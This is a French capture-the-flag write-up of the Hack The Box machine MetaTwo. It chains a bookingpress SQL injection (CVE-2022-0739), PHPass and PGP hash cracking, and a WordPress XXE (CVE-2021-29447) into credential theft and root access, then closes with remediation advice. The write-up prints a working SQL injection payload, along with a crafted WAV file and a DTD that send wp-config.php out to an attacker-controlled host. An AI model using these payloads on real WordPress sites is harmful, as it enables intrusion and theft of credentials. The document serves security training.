# Hack The Box — MetaTwo

> **OS :** Linux (Debian 11)
> **Service clé :** WordPress 5.6.2 (nginx, port 80)
> **Thème :** SQLi sur plugin WordPress (CVE-2022-0739), crack de hash PHPass, XXE dans la Media Library (CVE-2021-29447), exfiltration d'identifiants FTP, crack d'une clé privée PGP (Passpie)

## Vue d'ensemble

Le chemin de compromission se décompose en trois temps :

1. **Accès au back-office WordPress** : le plugin `bookingpress` 1.0.10 est vulnérable à une injection SQL (CVE-2022-0739) qui permet de vider la table `wp_users`. On casse le hash PHPass du compte `manager`.
2. **Accès initial (SSH)** : une XXE dans la Media Library (CVE-2021-29447), exploitable avec le compte `manager`, permet de lire `wp-config.php`. On y trouve des identifiants FTP, et sur le FTP un script contenant les identifiants SSH de `jnelson`.
3. **Escalade de privilèges** : le home de `jnelson` contient un coffre de mots de passe Passpie. On exfiltre et on casse la clé privée PGP qui le protège, ce qui donne le mot de passe de `root`.

---

## 1. Reconnaissance

### 1.1 Scan des ports

```bash
┌─[dashboard@parrot]─[~]
└──╼ $sudo nmap -p 21,22,80 -sC -sV 10.129.228.95 
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-23 11:52 UTC
Nmap scan report for 10.129.228.95
Host is up (0.036s latency).

PORT   STATE SERVICE VERSION
21/tcp open  ftp?
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey: 
|   3072 c4:b4:46:17:d2:10:2d:8f:ec:1d:c9:27:fe:cd:79:ee (RSA)
|   256 2a:ea:2f:cb:23:e8:c5:29:40:9c:ab:86:6d:cd:44:11 (ECDSA)
|_  256 fd:78:c0:b0:e2:20:16:fa:05:0d:eb:d8:3f:12:a4:ab (ED25519)
80/tcp open  http    nginx 1.18.0
|_http-server-header: nginx/1.18.0
|_http-title: Did not follow redirect to http://metapress.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 231.67 seconds
```

Trois services : FTP (21), SSH (22) et HTTP (80). La connexion anonyme au FTP n'est pas autorisée, on se concentre donc sur le web.

Le serveur HTTP redirige vers `http://metapress.htb/`. On ajoute cette entrée dans `/etc/hosts` pour résoudre le nom de domaine, puis on visite le site : il est construit avec WordPress.

### 1.2 Énumération de WordPress

On confirme la version de WordPress.

```bash
┌─[dashboard@parrot]─[~]
└──╼ $curl -s http://metapress.htb | grep WordPress
<meta name="generator" content="WordPress 5.6.2" />
				Proudly powered by <a href="https://wordpress.org/">WordPress</a>.			</div><!-- .powered-by -->
```

WPScan n'a pas réussi à énumérer les plugins, mais en parcourant le code source des différentes pages on repère le plugin **`bookingpress` en version `1.0.10`**.

```html
<link rel="stylesheet" id="bookingpress_element_css-css" href="http://metapress.htb/wp-content/plugins/bookingpress-appointment-booking/css/bookingpress_element_theme.css?ver=1.0.10" media="all">
```

### 1.3 Injection SQL (CVE-2022-0739)

Cette version de `bookingpress` est vulnérable à une **injection SQL non authentifiée** via la **CVE-2022-0739**. L'endpoint AJAX du plugin ne filtre pas correctement un paramètre, ce qui permet d'exécuter des requêtes `UNION`.

> Références : [exploit (viardant)](https://github.com/viardant/CVE-2022-0739) · [démo asciinema](https://asciinema.org/a/HeSO2mjs0g69V3a6KcvqwlM0P)

On utilise l'exploit pour extraire la base de données.

```bash
python3 booking-sqlinjector.py -u http://metapress.htb -nu http://metapress.htb/events/ -p ") UNION ALL SELECT NULL, bookingpress_user_login, bookingpress_user_firstname, -42287234, bookingpress_user_lastname, bookingpress_user_phone, NULL, @@VERSION, NULL FROM wp_bookingpress_customers -- asdf-" -a -o db_dump
```

On s'intéresse à la table `wp_users`.

```bash
┌─[dashboard@parrot]─[~/mes_venv/CVE-2022-0739/CVE-2022-0739]
└──╼ $jq . db_dump.json
<snip>
    "wp_users": [
      {
        "display_name": "admin",
        "user_status": "0",
        "user_activation_key": "",
        "user_registered": "2022-06-23 17:58:28",
        "user_url": "http://metapress.htb",
        "user_email": "admin@metapress.htb",
        "user_nicename": "admin",
        "user_pass": "$P$BGrGrgf2wToBS79i07Rk9sN4Fzk.TV.",
        "ID": "1",
        "user_login": "admin"
      },
      {
        "display_name": "manager",
        "user_status": "0",
        "user_activation_key": "",
        "user_registered": "2022-06-23 18:07:55",
        "user_url": "",
        "user_email": "manager@metapress.htb",
        "user_nicename": "manager",
        "user_pass": "$P$B4aNM28N0E.tMy/JIcnVMZbGcU16Q70",
        "ID": "2",
        "user_login": "manager"
      }
    ]
  }
```

### 1.4 Crack des hash PHPass

Les mots de passe de `wp_users` sont des hash **PHPass** (préfixe `$P$`), correspondant au mode `400` de Hashcat.

```bash
┌─[✗]─[dashboard@parrot]─[~/mes_venv/CVE-2022-0739/CVE-2022-0739]
└──╼ $hashcat -h | grep phpass
    400 | phpass    
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $hashcat -m 400 hash.txt /usr/share/wordlists/rockyou.txt
<snip>
$P$B4aNM28N0E.tMy/JIcnVMZbGcU16Q70:partylikearockstar 
<snip>
```

Le hash de `manager` tombe : **`manager:partylikearockstar`**. Celui d'`admin` résiste à la wordlist.

On peut donc se connecter au back-office WordPress avec le compte `manager`.

---

## 2. Accès initial

### 2.1 XXE dans la Media Library (CVE-2021-29447)

WordPress 5.6.2 tournant sous PHP 8 est vulnérable à la **CVE-2021-29447**, une **XXE (XML External Entity)** déclenchée lors de l'upload d'un fichier audio dans la Media Library. L'accès à cette fonctionnalité est précisément ce que donne le compte `manager`.

Le POC officiel de WPScan n'a pas fonctionné tel quel ; c'est la variante décrite par WPSec qui a permis de mener l'attaque.

> Références : [WPScan](https://wpscan.com/vulnerability/cbbe6c17-b24e-4be4-8937-c78472a138b5/) · [WPSec](https://blog.wpsec.com/wordpress-xxe-in-media-library-cve-2021-29447/)

Le principe repose sur deux fichiers :

- un fichier `.wav` malformé, uploadé dans la Media Library, qui embarque une entité XML externe pointant vers notre serveur ;
- un fichier `.dtd` hébergé sur notre machine, qui exfiltre le contenu du fichier cible encodé en Base64.

On construit le fichier `.wav` (l'entité `%remote` va charger notre DTD depuis notre serveur web).

```bash
┌─[✗]─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $echo -en 'RIFF\xb8\x00\x00\x00WAVEiXML\x7b\x00\x00\x00<?xml version="1.0"?><!DOCTYPE ANY[<!ENTITY % remote SYSTEM '"'"'http://10.10.15.114:8002/evil.dtd'"'"'>%remote;%init;%trick;]>\x00' > payload.wav
```

Le fichier `evil.dtd` lit `wp-config.php` via le wrapper `php://filter` (pour obtenir le contenu en Base64 et éviter les problèmes de caractères spéciaux), puis le renvoie en paramètre d'une requête HTTP vers notre serveur.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $cat evil.dtd 
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=../wp-config.php">
<!ENTITY % init "<!ENTITY &#x25; trick SYSTEM 'http://10.10.15.114:8002/?p=%file;'>" >
```

### 2.2 Exfiltration de `wp-config.php`

On démarre un serveur web local, puis on upload `payload.wav` dans la Media Library. La cible charge notre DTD puis nous renvoie le contenu du fichier.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $python3 -m http.server 8002
Serving HTTP on 0.0.0.0 port 8002 (http://0.0.0.0:8002/) ...
10.129.228.95 - - [24/Feb/2026 11:28:23] "GET /evil.dtd HTTP/1.1" 200 -
10.129.228.95 - - [24/Feb/2026 11:28:23] "GET /?p=PD9waHANCi8qKiBUaGUgbmFtZSBvZiB0aGUgZGF0YWJhc2UgZm9yIFdvcmRQcmVzcyAqLw0KZGVmaW5lKCAnREJfTkFNRScsICdibG9nJyApOw0KDQovKiogTXlTUUwgZGF0YWJhc2UgdXNlcm5hbWUgKi8NCmRlZmluZSggJ0RCX1VTRVInLCAnYmxvZycgKTsNCg0KLyoqIE15U1FMIGRhdGFiYXNlIHBhc3N3b3JkICovDQpkZWZpbmUoICdEQl9QQVNTV09SRCcsICc2MzVBcUBUZHFyQ3dYRlVaJyApOw0KDQovKiogTXlTUUwgaG9zdG <snip>
```

On décode le Base64 récupéré.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $echo "PD9waHANCi8qKiBUaGUgbmFtZSBvZi<snip>" | base64 -d
```

Contenu de `wp-config.php` :

```php
<?php
/** The name of the database for WordPress */
define( 'DB_NAME', 'blog' );

/** MySQL database username */
define( 'DB_USER', 'blog' );

/** MySQL database password */
define( 'DB_PASSWORD', '635Aq@TdqrCwXFUZ' );

/** MySQL hostname */
define( 'DB_HOST', 'localhost' );

/** Database Charset to use in creating database tables. */
define( 'DB_CHARSET', 'utf8mb4' );

/** The Database Collate type. Don't change this if in doubt. */
define( 'DB_COLLATE', '' );

define( 'FS_METHOD', 'ftpext' );
define( 'FTP_USER', 'metapress.htb' );
define( 'FTP_PASS', '9NYS_ii@FyL_p5M2NvJ' );
define( 'FTP_HOST', 'ftp.metapress.htb' );
define( 'FTP_BASE', 'blog/' );
define( 'FTP_SSL', false );

/**#@+
 * Authentication Unique Keys and Salts.
 * @since 2.6.0
 */
define( 'AUTH_KEY',         '?!Z$uGO*A6xOE5x,pweP4i*z;m`|.Z:X@)QRQFXkCRyl7}`rXVG=3 n>+3m?.B/:' );
define( 'SECURE_AUTH_KEY',  'x$i$)b0]b1cup;47`YVua/JHq%*8UA6g]0bwoEW:91EZ9h]rWlVq%IQ66pf{=]a%' );
define( 'LOGGED_IN_KEY',    'J+mxCaP4z<g.6P^t`ziv>dd}EEi%48%JnRq^2MjFiitn#&n+HXv]||E+F~C{qKXy' );
define( 'NONCE_KEY',        'SmeDr$$O0ji;^9]*`~GNe!pX@DvWb4m9Ed=Dd(.r-q{^z(F?)7mxNUg986tQO7O5' );
define( 'AUTH_SALT',        '[;TBgc/,M#)d5f[H*tg50ifT?Zv.5Wx=`l@v$-vH*<~:0]s}d<&M;.,x0z~R>3!D' );
define( 'SECURE_AUTH_SALT', '>`VAs6!G955dJs?$O4zm`.Q;amjW^uJrk_1-dI(SjROdW[S&~omiH^jVC?2-I?I.' );
define( 'LOGGED_IN_SALT',   '4[fS^3!=%?HIopMpkgYboy8-jl^i]Mw}Y d~N=&^JsI`M)FJTJEVI) N#NOidIf=' );
define( 'NONCE_SALT',       '.sU&CQ@IRlh O;5aslY+Fq8QWheSNxd6Ve#}w!Bq,h}V9jKSkTGsv%Y451F8L=bL' );

/**
 * WordPress Database Table prefix.
 */
$table_prefix = 'wp_';

/**
 * For developers: WordPress debugging mode.
 * @link https://wordpress.org/support/article/debugging-in-wordpress/
 */
define( 'WP_DEBUG', false );

/** Absolute path to the WordPress directory. */
if ( ! defined( 'ABSPATH' ) ) {
	define( 'ABSPATH', __DIR__ . '/' );
}

/** Sets up WordPress vars and included files. */
require_once ABSPATH . 'wp-settings.php';
```

On note des identifiants FTP pour le compte `metapress.htb`.

### 2.3 Accès FTP et récupération d'un script

On se connecte au FTP avec `metapress.htb:9NYS_ii@FyL_p5M2NvJ`.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $ftp metapress.htb@10.129.228.95
ftp> dir
229 Entering Extended Passive Mode (|||50762|)
150 Opening ASCII mode data connection for file list
drwxr-xr-x   5 metapress.htb metapress.htb     4096 Oct  5  2022 blog
drwxr-xr-x   3 metapress.htb metapress.htb     4096 Oct  5  2022 mailer
226 Transfer complete
ftp> cd mailer
250 CWD command successful
ftp> dir
229 Entering Extended Passive Mode (|||21558|)
150 Opening ASCII mode data connection for file list
drwxr-xr-x   4 metapress.htb metapress.htb     4096 Oct  5  2022 PHPMailer
-rw-r--r--   1 metapress.htb metapress.htb     1126 Jun 22  2022 send_email.php
226 Transfer complete
ftp> get send_email.php
```

Le répertoire `mailer` contient un script `send_email.php`, qu'on télécharge.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $cat send_email.php 
<?php
/*
 * This script will be used to send an email to all our users when ready for launch
*/

use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\SMTP;
use PHPMailer\PHPMailer\Exception;

require 'PHPMailer/src/Exception.php';
require 'PHPMailer/src/PHPMailer.php';
require 'PHPMailer/src/SMTP.php';

$mail = new PHPMailer(true);

$mail->SMTPDebug = 3;                               
$mail->isSMTP();            

$mail->Host = "mail.metapress.htb";
$mail->SMTPAuth = true;                          
$mail->Username = "jnelson@metapress.htb";                 
$mail->Password = "Cb4_JmWM8zUZWMu@Ys";                           
$mail->SMTPSecure = "tls";                           
$mail->Port = 587;                                   

$mail->From = "jnelson@metapress.htb";
$mail->FromName = "James Nelson";

$mail->addAddress("info@metapress.htb");

$mail->isHTML(true);

$mail->Subject = "Startup";
$mail->Body = "<i>We just started our new blog metapress.htb!</i>";

try {
    $mail->send();
    echo "Message has been sent successfully";
} catch (Exception $e) {
    echo "Mailer Error: " . $mail->ErrorInfo;
}
```

Ce script d'envoi d'e-mails contient les identifiants SMTP de `jnelson`. Rien ne garantit a priori que ce compte existe au niveau système (on pourrait le vérifier en relisant `/etc/passwd` via la XXE), mais la réutilisation de mot de passe est courante. On tente directement une connexion SSH.

### 2.4 Connexion SSH et flag utilisateur

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $ssh jnelson@10.129.228.95
jnelson@10.129.228.95's password: 
Linux meta2 5.10.0-19-amd64 #1 SMP Debian 5.10.149-2 (2022-10-21) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Tue Oct 25 12:51:26 2022 from 10.10.14.23
jnelson@meta2:~$ cat user.txt 
8d4e384ba757398370b95ea1112a7ba2
```

La réutilisation de mot de passe fonctionne.

> **Flag utilisateur :** `8d4e384ba757398370b95ea1112a7ba2`

---

## 3. Escalade de privilèges

### 3.1 Énumération

On vérifie d'abord les droits `sudo` et les binaires SUID : rien d'exploitable.

```bash
jnelson@meta2:~$ sudo -l

We trust you have received the usual lecture from the local System
Administrator. It usually boils down to these three things:

    #1) Respect the privacy of others.
    #2) Think before you type.
    #3) With great power comes great responsibility.

[sudo] password for jnelson: 
Sorry, user jnelson may not run sudo on meta2.
```

En revanche, le home de `jnelson` contient un répertoire `.passpie` qui attire l'attention.

```bash
jnelson@meta2:~$ ls -al
total 32
drwxr-xr-x 4 jnelson jnelson 4096 Oct 25  2022 .
drwxr-xr-x 3 root    root    4096 Oct  5  2022 ..
lrwxrwxrwx 1 root    root       9 Jun 26  2022 .bash_history -> /dev/null
-rw-r--r-- 1 jnelson jnelson  220 Jun 26  2022 .bash_logout
-rw-r--r-- 1 jnelson jnelson 3526 Jun 26  2022 .bashrc
drwxr-xr-x 3 jnelson jnelson 4096 Oct 25  2022 .local
dr-xr-x--- 3 jnelson jnelson 4096 Oct 25  2022 .passpie
-rw-r--r-- 1 jnelson jnelson  807 Jun 26  2022 .profile
-rw-r----- 1 root    jnelson   33 Feb 24 11:08 user.txt
jnelson@meta2:~$ ls .passpie -al
total 24
dr-xr-x--- 3 jnelson jnelson 4096 Oct 25  2022 .
drwxr-xr-x 4 jnelson jnelson 4096 Oct 25  2022 ..
-r-xr-x--- 1 jnelson jnelson    3 Jun 26  2022 .config
-r-xr-x--- 1 jnelson jnelson 5243 Jun 26  2022 .keys
dr-xr-x--- 2 jnelson jnelson 4096 Oct 25  2022 ssh
```

### 3.2 Passpie et la clé privée PGP

**Passpie** est un gestionnaire de mots de passe en ligne de commande. Il chiffre et déchiffre les entrées avec une paire de clés PGP, protégée par une passphrase.

> Documentation : [github.com/marcwebbie/passpie](https://github.com/marcwebbie/passpie#commands)

Un simple `passpie` affiche les entrées stockées, dont le mot de passe de `root`, mais masqué.

```bash
jnelson@meta2:~$ passpie
╒════════╤═════════╤════════════╤═══════════╕
│ Name   │ Login   │ Password   │ Comment   │
╞════════╪═════════╪════════════╪═══════════╡
│ ssh    │ jnelson │ ********   │           │
├────────┼─────────┼────────────┼───────────┤
│ ssh    │ root    │ ********   │           │
╘════════╧═════════╧════════════╧═══════════╛
```

L'idée est de récupérer la clé privée PGP (lisible dans `.passpie/.keys`) et de casser sa passphrase hors ligne. Une fois la passphrase connue, on pourra déchiffrer les mots de passe du coffre.

```bash
jnelson@meta2:~$ cat .passpie/.keys
-----BEGIN PGP PUBLIC KEY BLOCK-----

mQSuBGK4V9YRDADENdPyGOxVM7hcLSHfXg+21dENGedjYV1gf9cZabjq6v440NA1
<snip — bloc de clé publique>
-----END PGP PUBLIC KEY BLOCK-----
-----BEGIN PGP PRIVATE KEY BLOCK-----

lQUBBGK4V9YRDADENdPyGOxVM7hcLSHfXg+21dENGedjYV1gf9cZabjq6v440NA1
AiJBBC1QUbIHmaBrxngkbu/DD0gzCEWEr2pFusr/Y3yY4codzmteOW6Rg2URmxMD
<snip — bloc de clé privée>
WP4HAwKQfLVcyzeqrf8h02o0Q7OLrTXfDw4sd/a56XWRGGeGJgkRXzAqPQGWrsDC
6/eahMAwMFbfkhyWXlifgtfdcQme2XSUCNWtF6RCEAbYm0nAtDNQYXNzcGllIChB
=7Uo6
-----END PGP PRIVATE KEY BLOCK-----
```

### 3.3 Crack de la passphrase

On copie le bloc de clé privée dans un fichier local, puis on le convertit en un format exploitable par John avec `gpg2john`.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $gpg2john private.key > priv_hash.txt

File private.key
```

On lance le crack.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/MetaTwo]
└──╼ $john priv_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (gpg, OpenPGP / GnuPG Secret Key [32/64])
Cost 1 (s2k-count) is 65011712 for all loaded hashes
Cost 2 (hash algorithm [1:MD5 2:SHA1 3:RIPEMD160 8:SHA256 9:SHA384 10:SHA512 11:SHA224]) is 2 for all loaded hashes
Cost 3 (cipher algorithm [1:IDEA 2:3DES 3:CAST5 4:Blowfish 7:AES128 8:AES192 9:AES256 10:Twofish 11:Camellia128 12:Camellia192 13:Camellia256]) is 7 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
blink182         (Passpie)     
1g 0:00:00:01 DONE (2026-02-24 12:28) 0.6451g/s 105.8p/s 105.8c/s 105.8C/s ginger..blink182
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

La passphrase est **`blink182`**.

### 3.4 Déchiffrement du coffre et accès root

On exporte le coffre Passpie en fournissant la passphrase. Les mots de passe apparaissent alors en clair.

```bash
jnelson@meta2:~$ passpie export ~/password.db
Passphrase: 
jnelson@meta2:~$ cat password.db 
credentials:
- comment: ''
  fullname: root@ssh
  login: root
  modified: 2022-06-26 08:58:15.621572
  name: ssh
  password: !!python/unicode 'p7qfAZt4_A1xo_0x'
- comment: ''
  fullname: jnelson@ssh
  login: jnelson
  modified: 2022-06-26 08:58:15.514422
  name: ssh
  password: !!python/unicode 'Cb4_JmWM8zUZWMu@Ys'
handler: passpie
version: 1.0
```

On dispose du mot de passe de `root`. Il suffit de basculer de compte.

```bash
jnelson@meta2:~$ su root
Password: 
root@meta2:/home/jnelson# cat /root/root.txt 
b6e3e2cc81121a462c724d52404d3e86
```

> **Flag root :** `b6e3e2cc81121a462c724d52404d3e86`

---

## Récapitulatif

| Phase | Technique | Résultat |
|-------|-----------|----------|
| Reconnaissance | Scan Nmap + énumération WordPress | WordPress 5.6.2, plugin `bookingpress` 1.0.10 |
| Injection SQL | CVE-2022-0739 (SQLi non authentifiée) | Dump de `wp_users` |
| Crack de hash | PHPass avec Hashcat | `manager:partylikearockstar` |
| XXE | CVE-2021-29447 (Media Library) | Lecture de `wp-config.php`, identifiants FTP |
| Exfiltration FTP | Script `send_email.php` | Identifiants SSH de `jnelson` |
| Accès initial | Connexion SSH | Shell `jnelson` + flag utilisateur |
| Escalade | Clé privée PGP Passpie cassée avec John | Passphrase `blink182` → mot de passe `root` |

## Remédiations

- Maintenir WordPress, PHP et l'ensemble des plugins à jour : la chaîne entière repose sur deux CVE corrigées depuis longtemps (CVE-2022-0739 et CVE-2021-29447).
- Ne jamais stocker d'identifiants en clair dans des fichiers déposés sur un partage accessible (`wp-config.php`, `send_email.php`). Utiliser des variables d'environnement ou un gestionnaire de secrets côté serveur.
- Bannir la réutilisation de mots de passe entre services (SMTP, SSH, FTP). Chaque compte applicatif doit avoir un secret dédié.
- Protéger le coffre Passpie avec une passphrase robuste et hors wordlist : `blink182` est cassé en une seconde. Restreindre également les permissions de lecture sur la clé privée.
- Appliquer des mots de passe forts pour les comptes WordPress : `partylikearockstar` figure dans rockyou.
